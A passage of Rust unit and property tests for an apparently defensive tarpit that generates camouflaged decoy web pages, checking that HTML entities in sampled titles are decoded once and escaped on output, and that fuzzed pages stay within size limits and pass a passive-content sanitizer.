        ("&ldquo;Tom&rdquo; &amp; Co &copy;", "“Tom” & Co ©", "<title>“Tom” &amp; Co ©</title>"),
        ("A &lt;b&gt; C", "A b C", "<title>A b C</title>"),
    ] {
        let profile = title_of(&format!("<title>{raw}</title>"));
        assert_eq!(profile.site_title, title, "title of {raw:?}");
        let html = rendered_page(profile);
        assert!(html.contains(rendered), "{raw:?} must render as {rendered:?}: {html}");
    }
}

#[test]
fn test_camouflage_title_is_decoded_once_from_sample_to_page() {
    let profile = title_of("<title>Literal &amp;mdash; &amp;eacute; &amp;#8230;</title>");
    assert_eq!(profile.site_title, "Literal &mdash; &eacute; &#8230;");
    let html = rendered_page(profile);
    assert!(
        html.contains("<title>Literal &amp;mdash; &amp;eacute; &amp;#8230;</title>"),
        "a stored title is plain text and must not be decoded again: {html}"
    );
}

proptest! {
    #[test]
    fn prop_camouflage_never_panics_and_always_passes_sanitizer(raw_html in "\\PC{0,512}") {
        let profile = CamouflageProfile::extract_from_samples(&raw_html, Some(&raw_html), &[("Server", &raw_html)], SHOP_ORIGIN);
        prop_assert!(profile.site_title.chars().count() <= 80);
        prop_assert!(profile.lang.len() <= 16);
        prop_assert!(profile.body_class.len() <= 80);
        prop_assert!(profile.stylesheets.len() <= 4);
        prop_assert!(profile.url_prefixes.len() <= 8);

        let tarpit = CognitiveTarpit::with_camouflage(TEST_SECRET, SHOP_ORIGIN, MazeTemplate::Enterprise, Some(profile));
        let path = normalize_path("/prodotto/fuzz").expect("valid path");
        let html = tarpit.generate_http_node("fuzz-sess", &path, false);
        let json = tarpit.generate_http_node("fuzz-sess", &path, true);
        prop_assert!(PassiveOnlySanitizer::sanitize(html.body.as_str(), SHOP_ORIGIN).is_ok());
        prop_assert!(PassiveOnlySanitizer::sanitize(json.body.as_str(), SHOP_ORIGIN).is_ok());
    }
}
